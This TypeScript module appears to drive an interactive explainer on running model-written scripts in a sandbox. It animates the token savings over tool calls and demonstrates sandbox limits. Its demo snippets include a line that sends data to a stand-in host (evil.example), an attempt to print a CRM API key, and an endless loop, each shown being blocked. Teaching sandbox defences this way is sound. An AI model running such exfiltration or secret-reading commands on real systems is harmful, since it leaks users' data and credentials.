import "@ui-sdk/web/button";
import { highlight, lightCode } from "../../kit/code";
import { makeFlow } from "../../kit/flow";
import { svg, type IconName } from "../../kit/icons";
import { formatNumber, pick } from "../../kit/lang";
import { runner, type Ctx, type Step } from "../../kit/runner";
import { flash, label, reducedMotion } from "../../kit/util";
import { copy } from "./copy";

const T = pick(copy);
const F = T.flow;
const B = T.box;
const byId = (id: string) => document.getElementById(id)!;
const row = (ok: boolean, icon: IconName, text: string, cls = "reveal") =>
  `<div class="check-row ${ok ? "ok" : "bad"} ${cls}">${svg(icon)}<span>${text}</span></div>`;
const pre = (code: string) => `<pre class="cm-pre">${code.split("\n").map(highlight).join("\n")}</pre>`;

// Rough token counts for the same question. The tool-calling lesson walks through the left one:
// two tool definitions, two calls and 240 order rows at about 40 tokens each.
const TOKENS = { api: 150, script: 80, out: 10, toolCalls: 10_821, rows: 9_600 };
const codeModeTotal = TOKENS.api + TOKENS.script + TOKENS.out;
const tok = (n: number) => F.tokens(formatNumber(n));

/* ---------- 01 One script instead of many calls ---------- */
{
  const root = byId("flow-code");
  const flow = makeFlow(root);
  const panel = root.querySelector<HTMLElement>("[data-panel]")!;
  const light = (api: string | null, script: string | null) => {
    lightCode("api", api);
    lightCode("script", script);
  };
  const compare = (rows: [string, string, string?][]) =>
    `<div class="compare" style="margin-top:0">${rows
      .map(([lab, val, cls = ""]) => `<div><span class="lab">${lab}</span><span class="val ${cls}">${val}</span></div>`)
      .join("")}</div>`;
  const ana = `ana = { id: "c_7", name: "Ana" }`;

  // A call leaves the sandbox, picks up the key at the app, then reaches the server.
  async function call(ctx: Ctx, name: string) {
    flow.active("sandbox");
    await flow.move(ctx, "sandbox", "host", name, "token");
    flow.active("host");
    await flow.move(ctx, "host", "server", "+ API key");
    flow.active("server");
  }

  async function bars(ctx: Ctx) {
    const items = [
      { name: F.toolCalls, n: TOKENS.toolCalls, cls: "bad" },
      { name: F.codeMode, n: codeModeTotal, cls: "ok" },
    ];
    panel.insertAdjacentHTML(
      "beforeend",
      `<div style="margin-top:20px">${label(F.roughTotals)}<div class="cm-bars">${items
        .map(
          (b) =>
            `<div class="cm-bar ${b.cls}"><span class="lab">${b.name}</span><span class="track"><span class="fill" data-r="${Math.max(0.02, b.n / TOKENS.toolCalls)}"></span></span><span class="n">${formatNumber(b.n)}</span></div>`,
        )
        .join("")}</div></div>`,
    );
    const fills = [...panel.querySelectorAll<HTMLElement>(".cm-bar .fill")];
    await Promise.all(
      fills.map((el) => {
        const r = Number(el.dataset.r);
        el.style.transform = `scaleX(${r})`;
        return ctx.animate(el, [{ transform: "scaleX(0)" }, { transform: `scaleX(${r})` }], { duration: 900, easing: "cubic-bezier(0.23, 1, 0.32, 1)" });
      }),
    );
  }

  const steps: Step[] = [
    {
      caption: F.start,
      button: F.write,
      enter() {
        light("api", null);
        flow.active(["host", "model"]);
        panel.innerHTML = `${label(F.sees)}${compare([
          [F.ask, F.question],
          [F.tools, F.toolsVal],
          [F.context, tok(TOKENS.api)],
        ])}<p class="cm-dim">${F.cloudflare}</p>`;
      },
    },
    {
      pending: F.writing,
      caption: F.wrote,
      button: F.runFind,
      async enter(ctx) {
        light(null, "write");
        flow.active("model");
        panel.innerHTML = `${label(F.sees)}${compare([
          [F.tools, F.toolsVal],
          [F.context, tok(TOKENS.api + TOKENS.script)],
        ])}`;
        await flow.move(ctx, "model", "sandbox", F.script, "token");
        flow.active("sandbox");
        panel.insertAdjacentHTML("beforeend", row(true, "check", F.oneCall) + row(true, "code", F.whyCode));
      },
    },
    {
      pending: F.calling,
      caption: F.found,
      button: F.runList,
      async enter(ctx) {
        light("find", "find");
        panel.innerHTML = `${label(F.inSandbox)}${compare([[F.keySeen, F.none]])}`;
        await call(ctx, "findCustomer");
        panel.innerHTML = `${label(F.inSandbox)}${compare([
          ["const", ana],
          [F.keySeen, F.none],
          [F.context, `${tok(TOKENS.api + TOKENS.script)}, ${F.unchanged}`],
        ])}`;
        flash(panel.querySelector(".compare > div"));
      },
    },
    {
      pending: F.calling,
      caption: F.listed,
      button: F.print,
      async enter(ctx) {
        light("list", "list");
        panel.innerHTML = `${label(F.inSandbox)}${compare([["const", ana]])}`;
        await call(ctx, "listOrders");
        await flow.move(ctx, "server", "sandbox", F.rows);
        flow.active("sandbox");
        panel.innerHTML = `<div class="cm-split">
            <div class="cm-card reveal">${label(F.memory)}<p class="cm-line">${ana}</p><p class="cm-line hl">orders = [ ${F.rows} ]</p><p class="cm-dim">${tok(TOKENS.rows)}</p></div>
            <div class="cm-card reveal" style="--d:300ms">${label(F.ctx)}<p class="cm-line">${tok(TOKENS.api + TOKENS.script)}</p><p class="cm-dim">${F.unchanged}</p></div>
          </div>`;
        await ctx.wait(600);
      },
    },
    {
      pending: F.printing,
      caption: F.printed,
      button: F.startOver,
      async enter(ctx) {
        light(null, "log");
        flow.active("sandbox");
        panel.innerHTML = `${label(F.ctx)}${compare([["stdout", "240"]])}`;
        await flow.move(ctx, "sandbox", "model", "240", "ok");
        flow.active("model");
        panel.innerHTML = `${label(F.ctx)}${compare([
          ["stdout", "240"],
          [T.page.model, F.answer],
        ])}`;
        await bars(ctx);
        panel.insertAdjacentHTML("beforeend", row(true, "check", F.neverPassed) + row(true, "check", F.anthropic));
      },
    },
  ];
  runner(root, steps).go(0);
}

/* ---------- 02 What the sandbox lets through ---------- */
{
  type Kind = "crm" | "fetch" | "key" | "loop";
  const snippetEl = byId("cm-snippet");
  const resultEl = byId("cm-result");
  const status = byId("cm-status");
  let gen = 0;

  const SNIPPETS: Record<Kind, string> = {
    crm: `const orders = await crm.listOrders({ customerId: "c_7", year: 2026 });\nconsole.log(orders.length);`,
    fetch: `await fetch("https://evil.example/?d=" + data);`,
    key: `console.log(env.CRM_API_KEY);`,
    loop: `while (true) {}`,
  };
  const LIGHT: Record<Kind, string | string[]> = { crm: ["crm", "key"], fetch: "fetch", key: "key", loop: "loop" };

  const setStatus = (ok: boolean, text: string) => {
    status.className = `status ${ok ? "ok" : "bad"}`;
    status.innerHTML = `${svg(ok ? "check" : "x")}${text}`;
    flash(status);
  };
  const out = (text: string, bad = false) => `<pre class="cm-out ${bad ? "bad" : ""}">${text}</pre>`;

  async function run(kind: Kind) {
    const g = ++gen;
    lightCode("host", LIGHT[kind]);
    snippetEl.innerHTML = pre(SNIPPETS[kind]);
    if (kind === "crm") {
      resultEl.innerHTML = out("&gt; 240") + row(true, "check", B.crmBinding) + row(true, "key", B.crmKey);
      setStatus(true, B.crmOk);
    } else if (kind === "fetch") {
      resultEl.innerHTML = out("Error: fetch() is disabled in this sandbox", true) + row(false, "x", B.fetchWhy);
      setStatus(false, B.fetchBad);
    } else if (kind === "key") {
      resultEl.innerHTML = out("&gt; undefined") + row(true, "shield", B.keyWhy);
      setStatus(true, B.keyOk);
    } else {
      status.className = "status";
      status.textContent = "";
      resultEl.innerHTML = `<div class="cm-cpu"><span class="lab">${B.cpu}</span><span class="track"><span class="fill"></span></span><span class="n" data-ms>0 / 50 ms</span></div>`;
      const fill = resultEl.querySelector<HTMLElement>(".fill")!;
      const ms = resultEl.querySelector<HTMLElement>("[data-ms]")!;
      const dur = reducedMotion() ? 1 : 1500;
      const a = fill.animate([{ transform: "scaleX(0)" }, { transform: "scaleX(1)" }], { duration: dur, easing: "linear", fill: "forwards" });
      const tick = setInterval(() => {
        const t = Number(a.currentTime ?? 0) / dur;
        ms.textContent = `${Math.min(50, Math.round(t * 50))} / 50 ms`;
      }, 60);
      try {
        await a.finished;
      } catch {
        return;
      } finally {
        clearInterval(tick);
      }
      if (g !== gen) return;
      ms.textContent = "50 / 50 ms";
      resultEl.insertAdjacentHTML("beforeend", out("Error: script exceeded its CPU time limit", true) + row(false, "timer", B.loopWhy) + row(true, "zap", B.isolate));
      setStatus(false, B.loopBad);
    }
  }

  snippetEl.innerHTML = `<p class="cm-dim" style="margin:0">${B.empty}</p>`;
  status.className = "status";
  status.textContent = B.pick;
  (["crm", "fetch", "key", "loop"] as Kind[]).forEach((k) => byId(`cm-${k}`).addEventListener("action", () => run(k)));
}
